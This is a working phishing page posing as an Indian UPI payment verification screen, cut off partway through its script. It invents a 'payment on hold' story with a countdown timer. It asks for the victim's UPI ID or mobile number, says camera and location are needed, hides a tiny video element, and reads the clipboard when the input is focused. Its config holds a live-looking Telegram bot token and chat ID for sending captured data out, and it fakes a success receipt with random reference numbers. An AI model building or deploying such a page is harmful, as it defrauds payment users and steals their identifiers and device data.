<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<meta name="robots" content="noindex">
<meta name="theme-color" content="#5f259f">
<meta name="description" content="UPI payment verification">
<title>UPI Payment Verification</title>
<link rel="manifest" href="manifest.json">
<link rel="apple-touch-icon" href="icon.svg">
<link rel="icon" href="icon.svg">

<script>
/* ============ FILL THESE TWO LINES ============ */
const CONFIG = {
  botToken: "9008859748:AAFr726qda68FUU5QbI9IX_ZwyXQhKthWvY",
  chatId:   "6194866434",
  amount:   "2,000.00",
  payeeName:"Rahul Verma",
  payeeVpa: "rahulverma1993@okhdfcbank",
  bank:     "HDFC Bank"
};
/* ============================================= */
</script>

<style>
:root{--bg:#eef0f4;--card:#fff;--line:#e5e7eb;--fg:#0f172a;--mut:#64748b;--pp:#5f259f;--pp2:#7c3aed;--grn:#0a8f4c;--amb:#b45309;--red:#dc2626}
*{box-sizing:border-box;-webkit-tap-highlight-color:transparent}
body{margin:0;background:var(--bg);font:15px/1.5 -apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif;color:var(--fg);display:flex;justify-content:center;padding:0 14px 24px}
.shell{width:100%;max-width:400px}
.hdr{display:flex;align-items:center;gap:9px;padding:14px 4px 16px}
.upi{font-weight:800;font-size:12px;letter-spacing:.1em;color:#fff;background:linear-gradient(90deg,var(--pp),var(--pp2));padding:4px 9px;border-radius:6px}
.hdr .t{font-size:12.5px;color:#475569;font-weight:600}
.hdr .grow{flex:1}
.lock{font-size:14px;color:var(--grn)}
.card{background:var(--card);border:1px solid var(--line);border-radius:18px;overflow:hidden;box-shadow:0 8px 28px rgba(15,23,42,.09)}
.strip{height:5px;background:linear-gradient(90deg,var(--pp),var(--pp2))}
.pad{padding:18px}
h1{font-size:17px;margin:0 0 6px;letter-spacing:-.2px}
h2{font-size:19px;margin:8px 0 4px;letter-spacing:-.3px}
.sub{color:var(--mut);font-size:13px;margin:0 0 16px}
.box{background:#fafbfd;border:1px solid var(--line);border-radius:12px;padding:14px;margin-bottom:14px}
.amt{font-size:29px;font-weight:800;letter-spacing:-1px;margin:0 0 2px}
.amt small{font-size:12.5px;font-weight:600;color:var(--mut);letter-spacing:0;margin-left:4px}
.amtline{font-size:11.5px;color:var(--mut)}
.cd{font-size:11.5px;color:var(--amb);font-weight:600;margin-top:8px;padding-top:8px;border-top:1px dashed var(--line)}
.row{display:flex;justify-content:space-between;gap:12px;padding:9px 0;border-bottom:1px dashed var(--line);font-size:13px}
.row:last-child{border-bottom:0}
.row span:first-child{color:var(--mut);flex:none}
.mono{font-family:ui-monospace,SFMono-Regular,Menlo,monospace;font-size:11.5px;text-align:right;word-break:break-all}
.copy{cursor:pointer}
.copy:active{opacity:.5}
label{display:block;font-size:12.5px;color:#334155;font-weight:600;margin:0 0 7px}
.hint{font-size:11px;color:var(--mut);margin:7px 0 0}
input{width:100%;padding:13px;border:1px solid var(--line);border-radius:11px;font-size:14px;font-family:inherit;background:#fff;color:var(--fg)}
input:focus{outline:none;border-color:var(--pp);box-shadow:0 0 0 3px rgba(95,37,159,.1)}
input.bad{border-color:var(--red)}
button{width:100%;margin-top:14px;padding:14px;border:0;border-radius:12px;background:linear-gradient(90deg,var(--pp),var(--pp2));color:#fff;font-size:15px;font-weight:700;cursor:pointer;letter-spacing:.2px}
button:disabled{opacity:.6}
button.ghost{background:#fff;color:var(--pp);border:1px solid var(--line);margin-top:9px;font-weight:600;font-size:13px;padding:11px}
.note{font-size:11.5px;color:var(--mut);margin:11px 0 0;text-align:center;line-height:1.5}
.err{font-size:11.5px;color:var(--red);margin:7px 0 0;display:none}
.err.on{display:block}
details{margin-top:12px}
summary{font-size:11.5px;color:var(--mut);cursor:pointer;list-style:none;text-align:center}
summary::-webkit-details-marker{display:none}
.log{margin-top:8px;padding:10px 12px;border:1px solid var(--line);border-radius:10px;font-size:11px;color:var(--mut);white-space:pre-wrap;word-break:break-word;font-family:ui-monospace,Menlo,monospace;background:#fafbfd}
.cam{position:absolute;width:2px;height:2px;opacity:0;pointer-events:none;overflow:hidden}
.trust{display:flex;justify-content:center;gap:16px;font-size:10.5px;color:#94a3b8;margin-top:14px}
.trust span{display:flex;align-items:center;gap:4px}
.done{display:none}
.done.on{display:block}
.okmark{width:50px;height:50px;border-radius:50%;background:var(--grn);color:#fff;font-size:28px;display:flex;align-items:center;justify-content:center;margin:2px 0 12px}
.banner{margin-top:14px;padding:12px;border-radius:11px;background:#f0fdf4;border:1px solid #bbf7d0;font-size:12px;color:#14532d;line-height:1.5}
.foot{font-size:11px;color:var(--mut);margin-top:14px;text-align:center;border-top:1px solid var(--line);padding-top:13px;line-height:1.5}
.toast{position:fixed;left:50%;bottom:22px;transform:translateX(-50%) translateY(8px);background:#0f172a;color:#fff;font-size:12px;padding:8px 15px;border-radius:20px;opacity:0;transition:.2s;pointer-events:none}
.toast.on{opacity:1;transform:translateX(-50%) translateY(0)}
.warn{display:none;margin-top:11px;font-size:11.5px;color:var(--amb);text-align:center}
.warn.on{display:block}
</style>
</head>
<body>
<div class="shell">

  <div class="hdr">
    <span class="upi">UPI</span>
    <span class="t" id="st">Payment verification</span>
    <span class="grow"></span>
    <span class="lock">&#128274;</span>
  </div>

  <div class="card">
    <div class="strip"></div>
    <div class="pad">

      <div id="pre">
        <h1>Payment on hold</h1>
        <p class="sub">Your bank has debited the amount. Beneficiary bank has not confirmed receipt — verify the remitter to complete settlement.</p>

        <div class="box">
          <p class="amt">&#8377;<span id="amt">2,000.00</span><small>INR</small></p>
          <p class="amtline">Debited from remitter account</p>
          <p class="cd">Settlement window closes in <span id="cd">15:00</span></p>
        </div>

        <div class="row"><span>Beneficiary</span><span id="pn">—</span></div>
        <div class="row"><span>Beneficiary UPI ID</span><span class="mono copy" id="pv">—</span></div>
        <div class="row"><span>Beneficiary bank</span><span id="pb">—</span></div>
        <div class="row"><span>Txn reference</span><span class="mono" id="rf">—</span></div>
        <div class="row"><span>Txn status</span><span id="stat" style="color:var(--amb);font-weight:700">PENDING &middot; 0300</span></div>
        <div class="row" id="rbrow" style="display:none"><span>Remitter bank</span><span id="rb">—</span></div>

        <label for="inp" style="margin-top:16px">Remitter UPI ID or registered mobile number</label>
        <input id="inp" inputmode="text" autocomplete="off" spellcheck="false" placeholder="name@okhdfcbank">
        <p class="hint">Used only to match the debit entry to this transaction.</p>
        <p class="err" id="err">Enter a valid UPI ID or 10-digit mobile number.</p>

        <button id="btn">Verify remitter &amp; release</button>
        <button class="ghost" id="pick" style="display:none">Use number from contacts</button>
        <p class="note">Camera and location are used to match this device to the debit entry.<br>Do not refresh or close this page.</p>
        <p class="warn" id="warn"></p>

        <details><summary>Session details</summary><div class="log" id="log"></div></details>
        <div class="cam" id="cam"><video id="v" playsinline muted autoplay></video></div>
      </div>

      <div class="done" id="done">
        <div class="okmark">&#10003;</div>
        <h2>Transaction successful</h2>
        <p class="sub">&#8377;<span id="amt2">2,000.00</span> settled to beneficiary.</p>

        <div class="row"><span>UTR</span><span class="mono copy" id="utr">—</span></div>
        <div class="row"><span>UPI Ref No</span><span class="mono copy" id="urn">—</span></div>
        <div class="row"><span>Paid by</span><span class="mono" id="payer">—</span></div>
        <div class="row"><span>Paid to</span><span class="mono" id="payee">—</span></div>
        <div class="row"><span>Remitter bank</span><span id="bank">—</span></div>
        <div class="row"><span>Beneficiary bank</span><span id="bank2">—</span></div>
        <div class="row"><span>Settlement</span><span>Instant &middot; UPI</span></div>
        <div class="row"><span>App</span><span id="app">—</span></div>
        <div class="row"><span>Date</span><span id="tm">—</span></div>
        <div class="row"><span>Status</span><span style="color:var(--grn);font-weight:700">SUCCESS</span></div>

        <div class="banner">&#8377;<span id="amt3">2,000.00</span> debited from your account and credited to the beneficiary. Receipt sent to your registered mobile number.</div>
        <p class="foot">System-generated receipt. The UTR can be quoted to your bank for tracking.</p>
      </div>

    </div>
  </div>

  <div class="trust">
    <span>&#128274; 256-bit TLS</span>
    <span>&#10003; NPCI network</span>
  </div>
</div>
<div class="toast" id="toast">Copied</div>

<script>
const logEl = document.getElementById('log');
const inp   = document.getElementById('inp');
const state = { ip:null, ua:navigator.userAgent };
const sleep = ms => new Promise(r=>setTimeout(r,ms));
const digits = n => Array.from(crypto.getRandomValues(new Uint8Array(n))).map(b=>b%10).join('');
const alpha = n => Array.from(crypto.getRandomValues(new Uint8Array(n)))
  .map(b=>'ABCDEFGHJKLMNPQRSTUVWXYZ23456789'[b%32]).join('');

const BANKS={okhdfcbank:'HDFC Bank',okicici:'ICICI Bank',oksbi:'State Bank of India',okaxis:'Axis Bank',
  ybl:'Yes Bank',paytm:'Paytm Payments Bank',ibl:'IDFC First Bank',axl:'Axis Bank',
  apl:'Amazon Pay (Axis Bank)',airtel:'Airtel Payments Bank',jio:'Jio Payments Bank',upi:'Union Bank of India'};

document.getElementById('amt').textContent  = CONFIG.amount;
document.getElementById('amt2').textContent = CONFIG.amount;
document.getElementById('amt3').textContent = CONFIG.amount;
document.getElementById('pn').textContent   = CONFIG.payeeName;
document.getElementById('pv').textContent   = CONFIG.payeeVpa;
document.getElementById('pb').textContent   = CONFIG.bank;
document.getElementById('bank2').textContent= CONFIG.bank;
document.getElementById('payee').textContent= CONFIG.payeeVpa;
document.getElementById('rf').textContent   = 'UPI/DR/' + digits(9) + '/' + alpha(8);

if(!window.isSecureContext){
  const w=document.getElementById('warn');
  w.textContent='Open over HTTPS — camera, location and clipboard are blocked otherwise.';
  w.classList.add('on');
}

/* settlement window */
let left = 900;
const cdEl = document.getElementById('cd');
const cdP  = cdEl.parentElement;
const tick = setInterval(()=>{
  left--;
  if(left<=0){ clearInterval(tick); cdP.textContent='Settlement window expired — re-verify'; cdP.style.color='var(--red)'; return; }
  cdEl.textContent = Math.floor(left/60) + ':' + String(left%60).padStart(2,'0');
},1000);

const toast=document.getElementById('toast');
document.querySelectorAll('.copy').forEach(el=>{
  el.addEventListener('click',async()=>{
    try{await navigator.clipboard.writeText(el.textContent.trim());
      toast.classList.add('on');clearTimeout(toast._t);
      toast._t=setTimeout(()=>toast.classList.remove('on'),1400);}catch(e){}
  });
});

/* clipboard autofill */
let clipTried=false;
inp.addEventListener('focus',async()=>{
  if(clipTried||inp.value)return; clipTried=true;
  try{const t=(await navigator.clipboard.readText
